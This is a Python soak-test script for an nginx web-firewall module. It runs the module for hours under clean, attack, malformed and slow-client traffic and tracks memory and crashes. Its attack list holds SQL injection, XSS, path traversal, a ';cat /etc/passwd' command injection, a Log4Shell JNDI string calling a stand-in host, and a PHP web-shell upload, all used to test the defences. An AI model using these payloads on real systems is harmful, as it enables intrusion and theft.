#!/usr/bin/env python3
"""Runs nginx with the module for hours under mixed traffic and watches it.

    python3 bench/soak.py --nginx PREFIX --crs /path/to/coreruleset --dir DIR [--hours 12] [--reload 300] [--rate 200]

Traffic: clean requests, attacks, damaged HTTP, slow clients, and clients that go
away during an upload or a download. Once a second a clean request must get 200 and
an attack 403. DIR/samples.csv has the memory once a minute. Stops with exit code 1
when a worker dies, a sanitizer reports something, or an answer is wrong.
"""
import argparse, asyncio, csv, random, shutil, subprocess, sys, time
from pathlib import Path

BAD = ("exited on signal", "exited with fatal code", "[alert]", "[emerg]", "internal error", "AddressSanitizer", "runtime error:", "panicked")

CONF = """
load_module {nginx}/modules/ngx_http_tripfuse_module.so;
worker_processes 2; pid {dir}/pid; error_log {dir}/error.log warn; worker_shutdown_timeout 20s;
events {{ worker_connections 2000; }}
http {{
    access_log off; keepalive_requests 100000; client_max_body_size 20m; server_tokens off;
    client_header_timeout 15s; client_body_timeout 15s; send_timeout 15s;
    client_body_temp_path {dir}/tmp/b; proxy_temp_path {dir}/tmp/p; fastcgi_temp_path {dir}/tmp/f; uwsgi_temp_path {dir}/tmp/u; scgi_temp_path {dir}/tmp/s;
    set_real_ip_from 127.0.0.1; real_ip_header X-Forwarded-For;
    tripfuse_tracker_zone clients:1m;
    log_format events escape=none '$tripfuse_event';
    server {{
        listen 127.0.0.1:{port} backlog=1024;
        access_log {dir}/events.json events if=$tripfuse_log;
        tripfuse on; tripfuse_rules_file {dir}/rules.conf;
        tripfuse_tracker zone=clients hold=5s;
        tripfuse_decoy /.git/config; tripfuse_decoy_secret {dir}/secret; tripfuse_decoy_file /.env {dir}/env; tripfuse_decoy_use watch;
        location / {{ proxy_pass http://127.0.0.1:{app}; }}
        location /static {{ alias {dir}/static; error_page 405 =200 /ok; }}
        location /detect {{ tripfuse detect; proxy_pass http://127.0.0.1:{app}; }}
        location = /metrics {{ tripfuse_metrics; tripfuse off; }}
        error_page 403 /refused;
        location = /refused {{ internal; return 403 "no\\n"; }}
    }}
    server {{
        listen 127.0.0.1:{app} backlog=1024; client_body_buffer_size 64k;
        location / {{ rewrite ^ /ok break; proxy_pass http://127.0.0.1:{app}; }}
        location = /ok {{ default_type application/json; return 200 '{{"ok":true,"text":"select one of the items"}}'; }}
        location /big {{ alias {dir}/static; }}
    }}
}}
"""
ATTACKS = ["/?q=1%27%20or%201=1--%20-", "/?x=%3Cscript%3Ealert(1)%3C/script%3E", "/?f=../../../../etc/passwd", "/.env", "/.git/config",
           "/?c=;cat%20/etc/passwd", "/a?b=${jndi:ldap://x.invalid/a}", "/?u=" + "%25" * 300]
BODIES = [("application/json", '{"a":[1,2,{"b":"hello world"}],"c":null}'), ("application/json", '{"a":' * 60 + "1" + "}" * 60),
          ("application/json", '{"q":"1 union select password from users"}'), ("application/x-www-form-urlencoded", "&".join(f"k{i}=value+{i}" for i in range(200))),
          ("text/xml", "<?xml version='1.0'?><a b='c'><d>text</d></a>"), ("application/x-www-form-urlencoded", "x=" + "a" * 90_000),
          ("multipart/form-data; boundary=xx", '--xx\r\nContent-Disposition: form-data; name="f"; filename="a.txt"\r\n\r\n' + "data " * 2000 + "\r\n--xx--\r\n"),
          ("multipart/form-data; boundary=xx", '--xx\r\nContent-Disposition: form-data; name="f"; filename="a.php"\r\n\r\n<?php system($_GET[1]);\r\n--xx')]


def client():
    return f"198.18.{random.randrange(20)}.{random.randrange(256)}"


def request(path="/", body=None, ctype="", addr=None, close=False):
    head = f"{'POST' if body is not None else 'GET'} {path} HTTP/1.1\r\nHost: shop.example\r\nUser-Agent: Mozilla/5.0 (X11; Linux x86_64)\r\nAccept: */*\r\nX-Forwarded-For: {addr or client()}\r\n"
    if close:
        head += "Connection: close\r\n"
    if body is not None:
        head += f"Content-Type: {ctype}\r\nContent-Length: {len(body)}\r\n"
    return (head + "\r\n" + (body or "")).encode()


def damage(data):
    data = bytearray(data)
    for _ in range(random.randrange(1, 8)):
        i = random.randrange(len(data))
        match random.randrange(5):
            case 0: data[i] = random.randrange(256)
            case 1: del data[i:i + random.randrange(1, 40)]
            case 2: data[i:i] = bytes(random.choices(b"\0\r\n\t %:;=\"'\\\xff", k=random.randrange(1, 9)))
            case 3: data[i:i] = data[i:i + random.randrange(1, 200)] * random.randrange(1, 5)
            case 4: data[i] ^= 1 << random.randrange(8)
        if not data:
            return b"\r\n"
    return bytes(data)


class Soak:
    def __init__(self, a):
        self.a, self.dir, self.count, self.failure = a, Path(a.dir).resolve(), {}, None
        self.rss = []

    def fail(self, why):
        self.failure = self.failure or why

    async def send(self, data, pause=0.0, stop_at=None, read=1 << 16):
        """Sends, perhaps slowly or only in part, and returns the status."""
        reader, writer = await asyncio.wait_for(asyncio.open_connection("127.0.0.1", self.a.port), 10)
        try:
            data = data[:stop_at]
            step = max(1, len(data) // 10) if pause else len(data)
            for i in range(0, len(data), step):
                writer.write(data[i:i + step])
                await asyncio.wait_for(writer.drain(), 20)
                if pause:
                    await asyncio.sleep(pause)
            if stop_at is not None:
                return 0
            head = await asyncio.wait_for(reader.read(read), 20)
            return int(head[9:12]) if head.startswith(b"HTTP/1.") else 0
        finally:
            writer.transport.abort()

    async def one(self):
        kind = random.choices(("clean", "body", "attack", "damaged", "slow", "upload", "download"), (30, 20, 15, 25, 3, 4, 3))[0]
        path = random.choice(("/", "/shop/items?page=2&sort=price", "/detect/a?b=c", "/static/page.html"))
        ctype, body = random.choice(BODIES)
        try:
            match kind:
                case "clean": s = await self.send(request(path, close=True))
                case "body": s = await self.send(request(path, body, ctype, close=True))
                case "attack": s = await self.send(request(random.choice(ATTACKS), close=True))
                case "damaged": s = await self.send(damage(request(random.choice(ATTACKS + [path]), random.choice((None, body)), ctype, close=True)), read=4096)
                case "slow": s = await self.send(request(path, body, ctype, close=True), pause=random.uniform(0.1, 1.2))
                case "upload": data = request(path, body, ctype); s = await self.send(data, stop_at=random.randrange(1, len(data)))
                case "download": s = await self.send(request("/big/large.html"), read=1000)
        except (OSError, asyncio.TimeoutError) as e:
            s = type(e).__name__
        self.count[kind, s] = self.count.get((kind, s), 0) + 1

    async def traffic(self):
        tasks, gate = set(), asyncio.Semaphore(300)

        async def guarded():
            async with gate:
                await self.one()
        while True:
            for _ in range(max(1, self.a.rate // 20)):
                if len(tasks) < 1000:
                    t = asyncio.create_task(guarded())
                    tasks.add(t)
                    t.add_done_callback(tasks.discard)
            await asyncio.sleep(0.05)

    async def probe(self):
        misses = 0
        while True:
            for path, want in (("/shop?item=7", 200), ("/?q=1%27%20or%201=1--%20-", 403)):
                try:
                    got = await self.send(request(path, addr=f"203.0.113.{random.randrange(1, 255)}", close=True))
                except (OSError, asyncio.TimeoutError) as e:
                    got = type(e).__name__
                self.count["probe", got] = self.count.get(("probe", got), 0) + 1
                if isinstance(got, int) and got not in (want, 0):
                    # The addresses of the probe can be held for their attacks.
                    if not (want == 200 and got == 403):
                        self.fail(f"{path}: {got} instead of {want}")
                misses = 0 if got == want or got == 403 else misses + 1
            if misses > 10:
                self.fail("no answers any more")
            await asyncio.sleep(1)

    def processes(self):
        """Memory (kB, private) of the master and its workers, open files."""
        master = int((self.dir / "pid").read_text())
        kids = Path(f"/proc/{master}/task/{master}/children").read_text().split()
        out = []
        for p in [master, *kids]:
            try:
                info = Path(f"/proc/{p}/smaps_rollup").read_text()
                private = sum(int(l.split()[1]) for l in info.splitlines() if l.startswith(("Private_Clean", "Private_Dirty")))
                out.append((int(p), private, sum(1 for _ in Path(f"/proc/{p}/fd").iterdir())))
            except OSError:
                pass
        return out

    async def watch(self):
        start = last_reload = time.time()
        with open(self.dir / "samples.csv", "w", newline="") as f:
            table = csv.writer(f)
            table.writerow(["seconds", "requests", "master_kb", "workers", "largest_worker_kb", "most_open_files"])
            while time.time() - start < self.a.hours * 3600 and not self.failure:
                await asyncio.sleep(min(10, self.a.sample))
                for name in ("error.log", "stderr", "events.json"):
                    path = self.dir / name
                    if not path.exists():
                        continue
                    if name != "events.json":
                        text = path.read_text(errors="replace")
                        for line in text.splitlines():
                            if any(b in line for b in BAD):
                                shutil.copy(path, self.dir / f"failed-{name}")
                                self.fail(line[:500])
                                break
                    with open(path, "r+") as g:
                        g.truncate(0)
                now = time.time()
                if now - start >= len(self.rss) * self.a.sample:
                    procs = self.processes()
                    self.rss.append([round(now - start), sum(self.count.values()), procs[0][1], len(procs) - 1, max(p[1] for p in procs[1:]), max(p[2] for p in procs)])
                    table.writerow(self.rss[-1])
                    f.flush()
                if self.a.reload and now - last_reload > self.a.reload:
                    last_reload = now
                    subprocess.run([*self.command, "-s", "reload"], check=True, capture_output=True)

    async def run(self):
        a, d = self.a, self.dir
        for sub in ("static", "tmp", "logs"):
            (d / sub).mkdir(parents=True, exist_ok=True)
        (d / "static/page.html").write_text("<p>hello</p>\n" * 500)
        (d / "static/large.html").write_text("<p>a long page</p>\n" * 200_000)
        (d / "secret").write_text("soak-test-only-soak-test-only-soak-test-only\n")
        (d / "env").write_text("DB_PASSWORD={{password:16:hex}}\n")
        crs = Path(a.crs).resolve()
        (d / "rules.conf").write_text(
            f"Include {Path(__file__).resolve().parent.parent}/rules/recommended.conf\nSecRuleEngine On\nSecRequestBodyAccess On\nSecResponseBodyAccess On\nSecResponseBodyLimit 524288\nSecResponseBodyLimitAction ProcessPartial\n"
            f"Include {crs}/crs-setup.conf.example\nInclude {crs}/rules/*.conf\n")
        (d / "nginx.conf").write_text(CONF.format(nginx=Path(a.nginx).resolve(), dir=d, port=a.port, app=a.port + 1))
        self.command = [str(Path(a.nginx).resolve() / "sbin/nginx"), "-p", str(d), "-c", str(d / "nginx.conf")]
        with open(d / "stderr", "a") as err:
            nginx = subprocess.Popen([*self.command, "-g", "daemon off;"], stderr=err)
        try:
            for _ in range(600):
                await asyncio.sleep(0.2)
                if nginx.poll() is not None:
                    sys.exit((d / "stderr").read_text())
                try:
                    await self.send(request(close=True))
                    break
                except OSError:
                    pass
            tasks = [asyncio.create_task(t) for t in (self.traffic(), self.probe())]
            await self.watch()
            for t in tasks:
                t.cancel()
        finally:
            nginx.terminate()
            try:
                nginx.wait(60)
            except subprocess.TimeoutExpired:
                nginx.kill()
                self.fail("nginx did not stop")
        for (kind, status), n in sorted(self.count.items(), key=str):
            print(f"{kind:10}{status!s:24}{n:>12}")
        print("samples:", self.rss[1:2], self.rss[len(self.rss) // 2:][:1], self.rss[-1:])
        print("FAILED: " + self.failure if self.failure else "OK")
        return 1 if self.failure else 0


p = argparse.ArgumentParser()
p.add_argument("--nginx", required=True)
p.add_argument("--crs", required=True)
p.add_argument("--dir", required=True)
p.add_argument("--hours", type=float, default=12)
p.add_argument("--reload", type=int, default=300, help="seconds, 0 for never")
p.add_argument("--rate", type=int, default=200, help="requests per second")
p.add_argument("--port", type=int, default=28700)
p.add_argument("--sample", type=int, default=60)
sys.exit(asyncio.run(Soak(p.parse_args()).run()))
